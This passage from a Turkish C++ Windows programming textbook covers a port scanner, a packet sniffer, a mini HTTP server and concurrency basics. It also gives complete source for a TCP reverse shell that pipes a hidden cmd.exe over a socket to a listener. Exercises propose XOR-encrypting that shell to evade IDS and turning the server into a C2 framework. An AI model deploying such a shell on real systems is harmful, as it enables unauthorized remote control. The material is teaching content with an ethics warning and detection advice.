                      << totalPorts << " (" 
                      << (g_scannedCount * 100 / totalPorts) << "%)" << std::flush;
        }
        std::this_thread::sleep_for(std::chrono::milliseconds(200));
    }
    
    for (auto& t : threads) t.join();
}

int main(int argc, char* argv[]) {
    std::cout << "=== TCP Port Scanner ===" << std::endl;
    
    // Winsock başlat
    WSADATA wsa;
    if (WSAStartup(MAKEWORD(2, 2), &wsa) != 0) {
        std::cerr << "WSAStartup basarisiz!" << std::endl;
        return 1;
    }
    
    std::string targetIp = (argc > 1) ? argv[1] : "127.0.0.1";
    int startPort = (argc > 2) ? std::stoi(argv[2]) : 1;
    int endPort = (argc > 3) ? std::stoi(argv[3]) : 1024;
    int threads = (argc > 4) ? std::stoi(argv[4]) : 100;
    
    std::cout << "Hedef   : " << targetIp << std::endl;
    std::cout << "Aralik  : " << startPort << "-" << endPort << std::endl;
    std::cout << "Thread  : " << threads << std::endl;
    std::cout << "\n--- Tarama Basladi ---\n" << std::endl;
    
    auto start = std::chrono::steady_clock::now();
    
    ScanRange(targetIp, startPort, endPort, threads, 1000);
    
    auto elapsed = std::chrono::duration_cast<std::chrono::milliseconds>(
        std::chrono::steady_clock::now() - start
    ).count();
    
    std::cout << "\n\n--- Sonuc ---" << std::endl;
    std::cout << "Taranan port : " << (endPort - startPort + 1) << std::endl;
    std::cout << "Acik port    : " << g_openCount.load() << std::endl;
    std::cout << "Sure         : " << elapsed << " ms" << std::endl;
    
    WSACleanup();
    return 0;
}
```

---

## 17.3 — 🏭 Proje: TCP Reverse Shell (Eğitim Amaçlı)

Bu proje, bir makineden diğerine **uzaktan komut satırı erişimi** sağlar. Red-team operasyonlarının ve penetrasyon testlerinin temel aracıdır. **İki bileşen** var: listener (saldırgan tarafı) ve connector (hedef tarafı).

> **⚠ ETİK UYARI:** Bu kodu sadece **kendi sahip olduğunuz** sistemlerde ve **yasal test ortamlarında** kullanın. İzinsiz kullanım TCK 243-244 kapsamında suçtur.

```cpp
// === LISTENER (Saldırgan tarafı — komutları gönderir) ===
// reverse_shell_listener.cpp
// Derleme: cl /EHsc /W4 reverse_shell_listener.cpp ws2_32.lib
// Kullanım: reverse_shell_listener.exe 4444

#include <WinSock2.h>
#include <WS2tcpip.h>
#include <iostream>
#include <string>
#include <thread>

#pragma comment(lib, "ws2_32.lib")

void ReceiveOutput(SOCKET clientSock) {
    char buf[4096];
    while (true) {
        int received = recv(clientSock, buf, sizeof(buf) - 1, 0);
        if (received <= 0) break;
        buf[received] = '\0';
        std::cout << buf;
    }
}

int main(int argc, char* argv[]) {
    int port = (argc > 1) ? std::stoi(argv[1]) : 4444;
    
    std::cout << "=== Reverse Shell Listener ===" << std::endl;
    
    WSADATA wsa;
    WSAStartup(MAKEWORD(2, 2), &wsa);
    
    // TCP sunucu soketi oluştur
    SOCKET serverSock = socket(AF_INET, SOCK_STREAM, IPPROTO_TCP);
    
    // SO_REUSEADDR: Port hemen tekrar kullanılabilsin
    int opt = 1;
    setsockopt(serverSock, SOL_SOCKET, SO_REUSEADDR, 
               reinterpret_cast<char*>(&opt), sizeof(opt));
    
    sockaddr_in addr{};
    addr.sin_family = AF_INET;
    addr.sin_addr.s_addr = INADDR_ANY;  // Tüm arayüzlerden dinle
    addr.sin_port = htons(static_cast<u_short>(port));
    
    bind(serverSock, reinterpret_cast<sockaddr*>(&addr), sizeof(addr));
    listen(serverSock, 1);
    
    std::cout << "[*] Port " << port << " dinleniyor..." << std::endl;
    
    // Bağlantı bekle
    sockaddr_in clientAddr{};
    int addrLen = sizeof(clientAddr);
    SOCKET clientSock = accept(serverSock, 
                                reinterpret_cast<sockaddr*>(&clientAddr), &addrLen);
    
    char clientIp[INET_ADDRSTRLEN];
    inet_ntop(AF_INET, &clientAddr.sin_addr, clientIp, sizeof(clientIp));
    std::cout << "[+] Baglanti geldi: " << clientIp << ":" 
              << ntohs(clientAddr.sin_port) << std::endl;
    
    // Çıktı alma thread'i
    std::thread recvThread(ReceiveOutput, clientSock);
    recvThread.detach();
    
    // Komut gönder
    std::string cmd;
    while (true) {
        std::getline(std::cin, cmd);
        if (cmd == "exit") break;
        cmd += "\n";
        send(clientSock, cmd.c_str(), static_cast<int>(cmd.size()), 0);
    }
    
    closesocket(clientSock);
    closesocket(serverSock);
    WSACleanup();
    return 0;
}
```

```cpp
// === CONNECTOR (Hedef tarafı — cmd.exe'yi soket üzerinden yönlendirir) ===
// reverse_shell_connector.cpp
// Derleme: cl /EHsc /W4 reverse_shell_connector.cpp ws2_32.lib
// Kullanım: reverse_shell_connector.exe 192.168.1.100 4444

#include <WinSock2.h>
#include <WS2tcpip.h>
#include <Windows.h>
#include <iostream>

#pragma comment(lib, "ws2_32.lib")

int main(int argc, char* argv[]) {
    if (argc < 3) {
        std::cout << "Kullanim: " << argv[0] << " <listener_ip> <port>" << std::endl;
        return 1;
    }
    
    WSADATA wsa;
    WSAStartup(MAKEWORD(2, 2), &wsa);
    
    // Listener'a bağlan
    SOCKET sock = socket(AF_INET, SOCK_STREAM, IPPROTO_TCP);
    
    sockaddr_in addr{};
    addr.sin_family = AF_INET;
    inet_pton(AF_INET, argv[1], &addr.sin_addr);
    addr.sin_port = htons(static_cast<u_short>(std::stoi(argv[2])));
    
    if (connect(sock, reinterpret_cast<sockaddr*>(&addr), sizeof(addr)) != 0) {
        std::cerr << "Baglanti basarisiz!" << std::endl;
        return 1;
    }
    
    // ── cmd.exe'yi soket'e yönlendir ──
    // STARTUPINFO.hStdInput/Output/Error → soket handle
    // Böylece cmd.exe'nin girişi/çıkışı direkt ağ üzerinden gider
    
    STARTUPINFOA si{};
    si.cb = sizeof(si);
    si.dwFlags = STARTF_USESTDHANDLES; // Standart handle'ları kullan
    si.hStdInput  = reinterpret_cast<HANDLE>(sock); // Giriş: soket'ten oku
    si.hStdOutput = reinterpret_cast<HANDLE>(sock); // Çıkış: soket'e yaz
    si.hStdError  = reinterpret_cast<HANDLE>(sock); // Hata: soket'e yaz
    
    PROCESS_INFORMATION pi{};
    
    // cmd.exe'yi başlat — tüm I/O soket üzerinden
    CreateProcessA(
        nullptr,
        const_cast<char*>("cmd.exe"),
        nullptr, nullptr,
        TRUE,           // Handle'ları miras al (soket handle geçsin)
        CREATE_NO_WINDOW, // Pencere gösterme
        nullptr, nullptr,
        &si, &pi
    );
    
    // cmd.exe kapanana kadar bekle
    WaitForSingleObject(pi.hProcess, INFINITE);
    
    CloseHandle(pi.hProcess);
    CloseHandle(pi.hThread);
    closesocket(sock);
    WSACleanup();
    return 0;
}
```

> **Savunma Perspektifi:** Bu tür reverse shell bağlantılarını tespit etmek için:
> - `cmd.exe` veya `powershell.exe`'nin parent process'ine bakın — normal dışı parent şüphelidir
> - Standart handle'ları soket olan process'leri tespit edin
> - Outbound TCP bağlantılarını izleyin (özellikle yüksek portlar)
> - Bölüm 15'teki process callback ile `cmd.exe` oluşturmayı izleyin

---

## 17.4 — 🏭 Proje: Raw Socket Packet Sniffer

Raw socket ile ağ trafiğini yakalayan ve analiz eden araç. Wireshark'ın basitleştirilmiş hali:

```cpp
// packet_sniffer.cpp
// Derleme: cl /EHsc /W4 /std:c++17 packet_sniffer.cpp ws2_32.lib
// Kullanım: YÖNETİCİ OLARAK ÇALIŞTIR
//
// Raw socket ile tüm gelen IP paketlerini yakalar ve analiz eder.
// TCP/UDP/ICMP protokollerini ayırt eder.

#include <WinSock2.h>
#include <WS2tcpip.h>
#include <Windows.h>
#include <iostream>
#include <iomanip>
#include <cstring>
#include <map>
#include <atomic>

#pragma comment(lib, "ws2_32.lib")

#pragma pack(push, 1)
struct IPHeader {
    BYTE  verIhl;          // Versiyon (4 bit) + IHL (4 bit)
    BYTE  tos;
    WORD  totalLength;
    WORD  identification;
    WORD  flagsFragment;
    BYTE  ttl;
    BYTE  protocol;        // 6=TCP, 17=UDP, 1=ICMP
    WORD  checksum;
    DWORD srcAddr;
    DWORD dstAddr;
};

struct TCPHeader {
    WORD srcPort;
    WORD dstPort;
    DWORD seqNum;
    DWORD ackNum;
    BYTE  dataOffset;     // Üst 4 bit = header uzunluğu (32-bit words)
    BYTE  flags;          // SYN=0x02, ACK=0x10, FIN=0x01, RST=0x04, PSH=0x08
    WORD  window;
    WORD  checksum;
    WORD  urgentPtr;
};

struct UDPHeader {
    WORD srcPort;
    WORD dstPort;
    WORD length;
    WORD checksum;
};
#pragma pack(pop)

std::string IpToString(DWORD ip) {
    char buf[INET_ADDRSTRLEN];
    in_addr addr;
    addr.s_addr = ip;
    inet_ntop(AF_INET, &addr, buf, sizeof(buf));
    return buf;
}

std::string TcpFlagsToString(BYTE flags) {
    std::string s;
    if (flags & 0x02) s += "SYN ";
    if (flags & 0x10) s += "ACK ";
    if (flags & 0x01) s += "FIN ";
    if (flags & 0x04) s += "RST ";
    if (flags & 0x08) s += "PSH ";
    if (flags & 0x20) s += "URG ";
    return s.empty() ? "---" : s;
}

int main() {
    std::cout << "=== Packet Sniffer ===" << std::endl;
    
    WSADATA wsa;
    WSAStartup(MAKEWORD(2, 2), &wsa);
    
    // Raw socket oluştur — tüm IP paketlerini yakalar
    SOCKET rawSock = socket(AF_INET, SOCK_RAW, IPPROTO_IP);
    if (rawSock == INVALID_SOCKET) {
        std::cerr << "[-] Raw socket olusturulamadi: " << WSAGetLastError() << std::endl;
        std::cerr << "    Yonetici olarak calistirin!" << std::endl;
        return 1;
    }
    
    // Yerel IP'yi bul ve bind et
    char hostname[256];
    gethostname(hostname, sizeof(hostname));
    
    addrinfo hints{}, *result;
    hints.ai_family = AF_INET;
    getaddrinfo(hostname, nullptr, &hints, &result);
    
    sockaddr_in bindAddr{};
    bindAddr.sin_family = AF_INET;
    bindAddr.sin_addr = reinterpret_cast<sockaddr_in*>(result->ai_addr)->sin_addr;
    bindAddr.sin_port = 0;
    
    char localIp[INET_ADDRSTRLEN];
    inet_ntop(AF_INET, &bindAddr.sin_addr, localIp, sizeof(localIp));
    std::cout << "[+] Dinlenen IP: " << localIp << std::endl;
    
    bind(rawSock, reinterpret_cast<sockaddr*>(&bindAddr), sizeof(bindAddr));
    freeaddrinfo(result);
    
    // Promiscuous mode: TÜM paketleri yakala (sadece bize gidenleri değil)
    DWORD flag = RCVALL_ON;
    DWORD bytesReturned;
    WSAIoctl(rawSock, SIO_RCVALL, &flag, sizeof(flag), 
             nullptr, 0, &bytesReturned, nullptr, nullptr);
    
    std::cout << "[+] Promiscuous mode aktif. Paketler yakalaniyor...\n" << std::endl;
    
    // İstatistikler
    std::map<std::string, int> connectionCount;
    int tcpCount = 0, udpCount = 0, icmpCount = 0, otherCount = 0;
    
    BYTE buffer[65536];
    int packetNum = 0;
    
    std::cout << std::left
              << std::setw(6) << "#"
              << std::setw(8) << "PROTO"
              << std::setw(22) << "KAYNAK"
              << std::setw(22) << "HEDEF"
              << std::setw(8) << "BOYUT"
              << "DETAY" << std::endl;
    std::cout << std::string(80, '-') << std::endl;
    
    while (packetNum < 200) { // İlk 200 paket
        int received = recv(rawSock, reinterpret_cast<char*>(buffer), 
                            sizeof(buffer), 0);
        if (received <= 0) continue;
        
        auto* ip = reinterpret_cast<IPHeader*>(buffer);
        int ipHeaderLen = (ip->verIhl & 0x0F) * 4;
        
        std::string srcIp = IpToString(ip->srcAddr);
        std::string dstIp = IpToString(ip->dstAddr);
        std::string proto, detail;
        int srcPort = 0, dstPort = 0;
        
        if (ip->protocol == 6) { // TCP
            auto* tcp = reinterpret_cast<TCPHeader*>(buffer + ipHeaderLen);
            srcPort = ntohs(tcp->srcPort);
            dstPort = ntohs(tcp->dstPort);
            proto = "TCP";
            detail = TcpFlagsToString(tcp->flags);
            tcpCount++;
        }
        else if (ip->protocol == 17) { // UDP
            auto* udp = reinterpret_cast<UDPHeader*>(buffer + ipHeaderLen);
            srcPort = ntohs(udp->srcPort);
            dstPort = ntohs(udp->dstPort);
            proto = "UDP";
            detail = "len=" + std::to_string(ntohs(udp->length));
            udpCount++;
        }
        else if (ip->protocol == 1) { // ICMP
            proto = "ICMP";
            detail = "type=" + std::to_string(buffer[ipHeaderLen]);
            icmpCount++;
        }
        else {
            proto = "IP/" + std::to_string(ip->protocol);
            otherCount++;
        }
        
        std::string src = srcIp + ":" + std::to_string(srcPort);
        std::string dst = dstIp + ":" + std::to_string(dstPort);
        
        std::cout << std::left
                  << std::setw(6) << packetNum
                  << std::setw(8) << proto
                  << std::setw(22) << src
                  << std::setw(22) << dst
                  << std::setw(8) << ntohs(ip->totalLength)
                  << detail << std::endl;
        
        connectionCount[srcIp + " → " + dstIp]++;
        packetNum++;
    }
    
    // İstatistik özeti
    std::cout << "\n--- Istatistikler ---" << std::endl;
    std::cout << "TCP  : " << tcpCount << std::endl;
    std::cout << "UDP  : " << udpCount << std::endl;
    std::cout << "ICMP : " << icmpCount << std::endl;
    
    std::cout << "\n--- En Aktif Baglantilar ---" << std::endl;
    std::vector<std::pair<std::string, int>> sorted(
        connectionCount.begin(), connectionCount.end());
    std::sort(sorted.begin(), sorted.end(),
              [](auto& a, auto& b) { return a.second > b.second; });
    
    for (int i = 0; i < std::min(10, static_cast<int>(sorted.size())); i++) {
        std::cout << "  " << std::setw(6) << sorted[i].second << "x  " 
                  << sorted[i].first << std::endl;
    }
    
    closesocket(rawSock);
    WSACleanup();
    return 0;
}
```

---

## 17.5 — 🏭 Proje: Mini HTTP Sunucusu

Sıfırdan HTTP/1.1 sunucusu — web framework kullanmadan, pure socket programlama:

```cpp
// mini_http_server.cpp
// Derleme: cl /EHsc /W4 /std:c++17 mini_http_server.cpp ws2_32.lib
// Kullanım: mini_http_server.exe 8080
// Tarayıcıda: http://localhost:8080

#include <WinSock2.h>
#include <WS2tcpip.h>
#include <iostream>
#include <string>
#include <sstream>
#include <fstream>
#include <thread>
#include <filesystem>
#include <map>

#pragma comment(lib, "ws2_32.lib")
namespace fs = std::filesystem;

// MIME tipleri
std::map<std::string, std::string> mimeTypes = {
    {".html", "text/html"}, {".css", "text/css"}, {".js", "application/javascript"},
    {".png", "image/png"}, {".jpg", "image/jpeg"}, {".gif", "image/gif"},
    {".txt", "text/plain"}, {".json", "application/json"}, {".ico", "image/x-icon"}
};

std::string GetMimeType(const std::string& path) {
    auto ext = fs::path(path).extension().string();
    auto it = mimeTypes.find(ext);
    return (it != mimeTypes.end()) ? it->second : "application/octet-stream";
}

// HTTP response oluştur
std::string MakeResponse(int statusCode, const std::string& statusText,
                          const std::string& contentType, const std::string& body) {
    std::ostringstream resp;
    resp << "HTTP/1.1 " << statusCode << " " << statusText << "\r\n";
    resp << "Content-Type: " << contentType << "\r\n";
    resp << "Content-Length: " << body.size() << "\r\n";
    resp << "Connection: close\r\n";
    resp << "Server: MiniHTTP/1.0 (C++ Winsock)\r\n";
    resp << "\r\n";
    resp << body;
    return resp.str();
}

// Tek bir client'ı işle
void HandleClient(SOCKET clientSock, sockaddr_in clientAddr) {
    char clientIp[INET_ADDRSTRLEN];
    inet_ntop(AF_INET, &clientAddr.sin_addr, clientIp, sizeof(clientIp));
    
    // HTTP request'i oku
    char buf[8192];
    int received = recv(clientSock, buf, sizeof(buf) - 1, 0);
    if (received <= 0) { closesocket(clientSock); return; }
    buf[received] = '\0';
    
    // İlk satırı parse et: "GET /path HTTP/1.1"
    std::string request(buf);
    std::istringstream reqStream(request);
    std::string method, path, version;
    reqStream >> method >> path >> version;
    
    std::cout << "[" << clientIp << "] " << method << " " << path << std::endl;
    
    std::string response;
    
    if (path == "/") {
        // Ana sayfa
        std::string html = R"(
<!DOCTYPE html>
<html>
<head><title>Mini HTTP Server</title>
<style>
body { font-family: 'Segoe UI', sans-serif; max-width: 800px; margin:0 auto; 
       padding:20px; background:#0d1117; color:#c9d1d9; }
h1 { color:#58a6ff; border-bottom:1px solid #30363d; padding-bottom:8px; }
.info { background:#161b22; padding:15px; border-radius:6px; margin:10px 0;
        border:1px solid #30363d; }
code { color:#f0883e; }
</style></head>
<body>
<h1>🖥️ Mini HTTP Server</h1>
<div class="info">
<p>Bu sunucu <code>pure Winsock</code> ile C++ dilinde yazildi.</p>
<p>Hicbir framework kullanilmadi — sadece <code>socket()</code>, 
   <code>bind()</code>, <code>listen()</code>, <code>accept()</code>.</p>
</div>
<h2>Endpointler</h2>
<ul>
<li><a href="/info">/info</a> — Sistem bilgileri</li>
<li><a href="/connections">/connections</a> — Aktif TCP baglantilari</li>
</ul>
</body></html>)";
        response = MakeResponse(200, "OK", "text/html", html);
    }
    else if (path == "/info") {
        // Sistem bilgisi JSON olarak
        char compName[256];
        DWORD size = sizeof(compName);
        GetComputerNameA(compName, &size);
        
        MEMORYSTATUSEX mem{};
        mem.dwLength = sizeof(mem);
        GlobalMemoryStatusEx(&mem);
        
        std::ostringstream json;
        json << "{\n";
        json << "  \"computer\": \"" << compName << "\",\n";
        json << "  \"pid\": " << GetCurrentProcessId() << ",\n";
        json << "  \"ram_total_mb\": " << (mem.ullTotalPhys / 1048576) << ",\n";
        json << "  \"ram_used_mb\": " << ((mem.ullTotalPhys - mem.ullAvailPhys) / 1048576) << ",\n";
        json << "  \"ram_usage_pct\": " << mem.dwMemoryLoad << "\n";
        json << "}";
        
        response = MakeResponse(200, "OK", "application/json", json.str());
    }
    else {
        response = MakeResponse(404, "Not Found", "text/plain", "404 Not Found");
    }
    
    send(clientSock, response.c_str(), static_cast<int>(response.size()), 0);
    closesocket(clientSock);
}

int main(int argc, char* argv[]) {
    int port = (argc > 1) ? std::stoi(argv[1]) : 8080;
    
    WSADATA wsa;
    WSAStartup(MAKEWORD(2, 2), &wsa);
    
    SOCKET serverSock = socket(AF_INET, SOCK_STREAM, IPPROTO_TCP);
    int opt = 1;
    setsockopt(serverSock, SOL_SOCKET, SO_REUSEADDR,
               reinterpret_cast<char*>(&opt), sizeof(opt));
    
    sockaddr_in addr{};
    addr.sin_family = AF_INET;
    addr.sin_addr.s_addr = INADDR_ANY;
    addr.sin_port = htons(static_cast<u_short>(port));
    
    bind(serverSock, reinterpret_cast<sockaddr*>(&addr), sizeof(addr));
    listen(serverSock, 10);
    
    std::cout << "=== Mini HTTP Server ===" << std::endl;
    std::cout << "[+] http://localhost:" << port << " dinleniyor...\n" << std::endl;
    
    while (true) {
        sockaddr_in clientAddr{};
        int addrLen = sizeof(clientAddr);
        SOCKET clientSock = accept(serverSock,
                                    reinterpret_cast<sockaddr*>(&clientAddr), &addrLen);
        if (clientSock != INVALID_SOCKET) {
            std::thread(HandleClient, clientSock, clientAddr).detach();
        }
    }
    
    closesocket(serverSock);
    WSACleanup();
    return 0;
}
```

---

## 17.6 — Bölüm Özeti

| Proje | Teknik | Sektörel Karşılık |
|-------|--------|-------------------|
| `port_scanner.cpp` | Multithreaded TCP connect scan + banner grab | nmap connect scan |
| `reverse_shell_listener/connector.cpp` | Soket I/O yönlendirme ile cmd.exe uzaktan erişim | Metasploit reverse_tcp |
| `packet_sniffer.cpp` | Raw socket + promiscuous mode ile paket yakalama | Wireshark/tcpdump |
| `mini_http_server.cpp` | Pure Winsock HTTP/1.1 sunucusu, JSON API | Temel web sunucu mantığı |

---

## 📝 Bölüm Sonu Ödevi

### Ödev 1: "Network Connection Monitor" (Orta)

Sistemdeki tüm aktif TCP bağlantılarını gerçek zamanlı izleyen araç:
- `GetExtendedTcpTable` ile bağlantı listesi al
- Her bağlantı için: local/remote IP:port, durum (ESTABLISHED, LISTEN...), sahip PID
- 3 saniyede bir yenile, yeni bağlantıları `[YENİ]` olarak işaretle
- Bilinen kötü IP'lere bağlantı tespiti (basit blacklist)

### Ödev 2: "Encrypted Reverse Shell" (İleri)

`reverse_shell_connector.cpp`'yi geliştir:
- Tüm trafiği XOR ile şifrele (basit ama IDS'i atlatır)
- Bağlantı kopunca otomatik yeniden bağlan (reconnect loop)
- Dosya upload/download komutu ekle
- Savunma: Bu şifreli trafiği nasıl tespit edersin? (Entropy analizi)

### Ödev 3: "HTTP C2 Framework" (Kısım III Hazırlık)

Mini HTTP sunucusunu C2 (Command & Control) framework'üne dönüştür:
- Agent (hedef): HTTP GET ile komut çek, HTTP POST ile sonuç gönder
- Server: Gelen agent'ları listele, komut gönder, sonuç al
- Polling bazlı (agent her N saniyede sunucuya bağlanır)
- Bu proje Bölüm 29-30'daki ileri evasion konularına hazırlık

---

*Sonraki Bölüm: **Bölüm 18 — Modern C++ ile Eşzamanlılık: std::thread, Lock-Free, Coroutines ve Thread Pool Mimarisi***


# BÖLÜM 18: Modern C++ ile Eşzamanlılık — std::thread, Lock-Free, Coroutines ve Thread Pool

**Yazar:** Berkehan Arda ÖZDEMİR (2250356014)

---

> *"Tek çekirdekli CPU'lar çağı kapandı. 2024'te 32 çekirdekli masaüstü işlemciler var. Eşzamanlılık bilmeyen bir C++ mühendisi, 32 şeritli otoyolda tek şeritte giden bir sürücüdür."*

---

## 18.0 — Bu Bölümde Ne Öğreneceksin?

- `std::thread`, `std::mutex`, `std::condition_variable` ile temel eşzamanlılık
- **Data race**, **deadlock**, **priority inversion** sorunlarını anlama ve çözme
- **Lock-free** veri yapıları ve `std::atomic` ile ultra-yüksek performans
- C++20 `std::jthread` ve cooperative cancellation
- **Thread Pool** mimarisi — production-grade iş kuyruğu
- C++20 **Coroutines** — async/await paradigması
- Gerçek proje: multithreaded dosya hasher, concurrent queue, work-stealing thread pool

---

## 18.1 — Thread Temelleri (Kompakt)

### 🏘️ Köylü Mantığı

Bir restoranda tek garson var. 20 masa bekliyor. Garson her masaya sırayla gidiyor — yavaş. 5 garson olsa? Her biri 4 masaya baksa? Çok daha hızlı. Ama aynı anda aynı kasaya giderlerse kargaşa çıkar (data race). Kasaya sıra ile gitmek gerekir (mutex).

### 🔬 Thread vs Process

| Özellik | Process | Thread |
|---------|---------|--------|
| Adres uzayı | Bağımsız (izole) | Paylaşımlı (aynı process içinde) |
| Oluşturma maliyeti | Yüksek (~ms) | Düşük (~μs) |
| İletişim | IPC gerekli (pipe, shared memory) | Doğrudan bellek paylaşımı |
| Hata etkisi | Bir process çökerse diğeri etkilenmez | Bir thread çökerse tüm process çöker |
| Context switch | Pahalı (TLB flush, page table değişimi) | Ucuz (sadece register + stack) |

---

## 18.2 — 🏭 Proje: Multithreaded Dosya Hasher

Bir dizindeki tüm dosyaların SHA-256 hash'ini çok thread'li olarak hesaplayan araç. Duplicate dosya tespiti ve forensic doğrulama için kullanılır:

```cpp
// file_hasher.cpp
// Derleme: cl /EHsc /W4 /std:c++17 file_hasher.cpp bcrypt.lib
// Kullanım: file_hasher.exe C:\Windows\System32
//
// Bir dizindeki tüm dosyaları paralel olarak hash'ler.
// CryptoAPI (BCrypt) ile SHA-256 hesaplanır.

#include <Windows.h>
#include <bcrypt.h>
#include <iostream>
#include <filesystem>
#include <fstream>
#include <vector>
#include <string>
#include <thread>
#include <mutex>
#include <queue>
#include <condition_variable>
#include <atomic>
#include <iomanip>
#include <map>
#include <chrono>

#pragma comment(lib, "bcrypt.lib")
namespace fs = std::filesystem;

std::mutex g_mutex;
std::map<std::string, std::vector<std::string>> g_hashMap; // hash → dosya listesi
std::atomic<int> g_fileCount{0};
std::atomic<int64_t> g_totalBytes{0};

// SHA-256 hesapla (BCrypt API)
std::string ComputeSHA256(const std::string& filePath) {
    BCRYPT_ALG_HANDLE hAlg = nullptr;
    BCRYPT_HASH_HANDLE hHash = nullptr;
    
    BCryptOpenAlgorithmProvider(&hAlg, BCRYPT_SHA256_ALGORITHM, nullptr, 0);
    if (!hAlg) return "";
    
    DWORD hashLen = 0, resultLen = 0;
    BCryptGetProperty(hAlg, BCRYPT_HASH_LENGTH, 
                      reinterpret_cast<PUCHAR>(&hashLen), sizeof(hashLen), 
                      &resultLen, 0);
    
    std::vector<UCHAR> hashValue(hashLen);
    BCryptCreateHash(hAlg, &hHash, nullptr, 0, nullptr, 0, 0);
    
    // Dosyayı bloklar halinde oku (büyük dosyalar için)
    std::ifstream file(filePath, std::ios::binary);
    if (!file) {
        BCryptDestroyHash(hHash);
        BCryptCloseAlgorithmProvider(hAlg, 0);
        return "";
    }
    
    char buffer[65536]; // 64 KB bloklar
    while (file.read(buffer, sizeof(buffer)) || file.gcount() > 0) {
        BCryptHashData(hHash, reinterpret_cast<PUCHAR>(buffer),
                       static_cast<ULONG>(file.gcount()), 0);
        g_totalBytes += file.gcount();
    }
    
    BCryptFinishHash(hHash, hashValue.data(), hashLen, 0);
    BCryptDestroyHash(hHash);
    BCryptCloseAlgorithmProvider(hAlg, 0);
    
    // Hex string'e çevir
    std::ostringstream hex;
    for (ULONG i = 0; i < hashLen; i++) {
        hex << std::setfill('0') << std::setw(2) << std::hex 
            << static_cast<int>(hashValue[i]);
    }
    return hex.str();
}

// ══════════════════════════════════════════════════
// Thread-Safe İş Kuyruğu
// ══════════════════════════════════════════════════
// Producer-Consumer pattern:
// Ana thread dosyaları kuyruğa ekler (produce)
// Worker thread'ler kuyruktan alır ve hash'ler (consume)

template<typename T>
class ThreadSafeQueue {
private:
    std::queue<T> queue_;
    mutable std::mutex mutex_;
    std::condition_variable cv_;
    bool done_ = false;

public:
    void Push(T item) {
        {
            std::lock_guard<std::mutex> lock(mutex_);
            queue_.push(std::move(item));
        }
        cv_.notify_one(); // Bekleyen bir thread'i uyandır
    }
    
    // Kuyruktan eleman al. Kuyruk boşsa BEKLE.
    // done_ true ve kuyruk boşsa false dön (iş bitti).
    bool Pop(T& item) {
        std::unique_lock<std::mutex> lock(mutex_);
        // condition_variable.wait: koşul sağlanana kadar bekle
        // Spurious wakeup'ları önlemek için predicate kullanılır
        cv_.wait(lock, [this] { return !queue_.empty() || done_; });
        
        if (queue_.empty()) return false; // İş bitti
        
        item = std::move(queue_.front());
        queue_.pop();
        return true;
    }
    
    void Done() {
        {
            std::lock_guard<std::mutex> lock(mutex_);
            done_ = true;
        }
        cv_.notify_all(); // TÜM bekleyen thread'leri uyandır
    }
};

int main(int argc, char* argv[]) {
    std::string targetDir = (argc > 1) ? argv[1] : ".";
    int threadCount = std::max(1u, std::thread::hardware_concurrency());
    
    std::cout << "=== Multithreaded Dosya Hasher ===" << std::endl;
    std::cout << "Dizin   : " << targetDir << std::endl;
    std::cout << "Thread  : " << threadCount << std::endl;
    
    auto startTime = std::chrono::steady_clock::now();
    
    ThreadSafeQueue<std::string> workQueue;
    
    // Worker thread'leri başlat
    std::vector<std::thread> workers;
    for (int i = 0; i < threadCount; i++) {
        workers.emplace_back([&workQueue]() {
            std::string filePath;
            while (workQueue.Pop(filePath)) {
                std::string hash = ComputeSHA256(filePath);
                if (hash.empty()) continue;
                
                g_fileCount++;
                
                std::lock_guard<std::mutex> lock(g_mutex);
                g_hashMap[hash].push_back(filePath);
            }
        });
    }
    
    // Dosyaları kuyruğa ekle
    int enqueued = 0;
    try {
        for (auto& entry : fs::recursive_directory_iterator(targetDir,
                  fs::directory_options::skip_permission_denied)) {
            if (entry.is_regular_file() && entry.file_size() > 0 &&
                entry.file_size() < 100 * 1024 * 1024) { // Max 100 MB
                workQueue.Push(entry.path().string());
                enqueued++;
            }
        }
    } catch (...) {}
    
    workQueue.Done(); // Tüm dosyalar eklendi
    
    // Thread'lerin bitmesini bekle
    for (auto& w : workers) w.join();
    
    auto elapsed = std::chrono::duration_cast<std::chrono::milliseconds>(
        std::chrono::steady_clock::now() - startTime
    ).count();
    
    // Sonuçlar
    std::cout << "\n--- Sonuc ---" << std::endl;
    std::cout << "Dosya sayisi : " << g_fileCount.load() << std::endl;
    std::cout << "Toplam veri  : " << (g_totalBytes.load() / 1048576) << " MB" << std::endl;
    std::cout << "Sure         : " << elapsed << " ms" << std::endl;
    std::cout << "Hiz          : " 
              << (g_totalBytes.load() / 1048576 * 1000 / std::max(1LL, elapsed)) 
              << " MB/s" << std::endl;
    
    // Duplicate dosyaları göster
    int duplicateGroups = 0;
    for (auto& [hash, files] : g_hashMap) {
        if (files.size() > 1) {
            if (duplicateGroups == 0) {
                std::cout << "\n--- Duplicate Dosyalar ---" << std::endl;
            }
            duplicateGroups++;
            if (duplicateGroups <= 10) { // İlk 10 grubu göster
                std::cout << "\n  Hash: " << hash.substr(0, 16) << "..." << std::endl;
                for (auto& f : files) {
                    std::cout << "    → " << f << std::endl;
                }
            }
        }
    }
    
    if (duplicateGroups > 0) {
        std::cout << "\nToplam " << duplicateGroups 
                  << " duplicate grup tespit edildi." << std::endl;
    }
    
    return 0;
}
```

---

## 18.3 — Data Race, Deadlock ve Çözümleri

### 🔬 Data Race

```cpp
// YANLIŞ — Data Race!
int counter = 0;

void Increment() {
    for (int i = 0; i < 1000000; i++) {
        counter++; // READ-MODIFY-WRITE — atomik DEĞİL!
        // counter++ aslında 3 adım:
        // 1. counter'ı register'a oku
        // 2. Register'ı artır
        // 3. Register'ı counter'a geri yaz
        // İki thread aynı anda yaparsa değer kaybolur!
    }
}
// 2 thread çalıştırınca sonuç: 1234567 (2000000 olması gerekirdi!)

// DOĞRU — std::atomic
std::atomic<int> safeCounter{0};

void SafeIncrement() {
    for (int i = 0; i < 1000000; i++) {
        safeCounter.fetch_add(1, std::memory_order_relaxed);
        // Tek atomik CPU talimatı: lock xadd
    }
}

// DOĞRU — std::mutex
std::mutex mtx;
int protectedCounter = 0;

void MutexIncrement() {
    for (int i = 0; i < 1000000; i++) {
        std::lock_guard<std::mutex> lock(mtx);
        protectedCounter++; // Mutex koruması altında güvenli
    }
}
```

### 🔬 Deadlock

```cpp
// DEADLOCK SENARYOSU:
std::mutex mutexA, mutexB;

void Thread1() {
    std::lock_guard<std::mutex> lockA(mutexA);  // A'yı kitle
    std::this_thread::sleep_for(1ms);
    std::lock_guard<std::mutex> lockB(mutexB);  // B'yi bekle → DEADLOCK!
}

void Thread2() {
    std::lock_guard<std::mutex> lockB(mutexB);  // B'yi kitl
    std::this_thread::sleep_for(1ms);
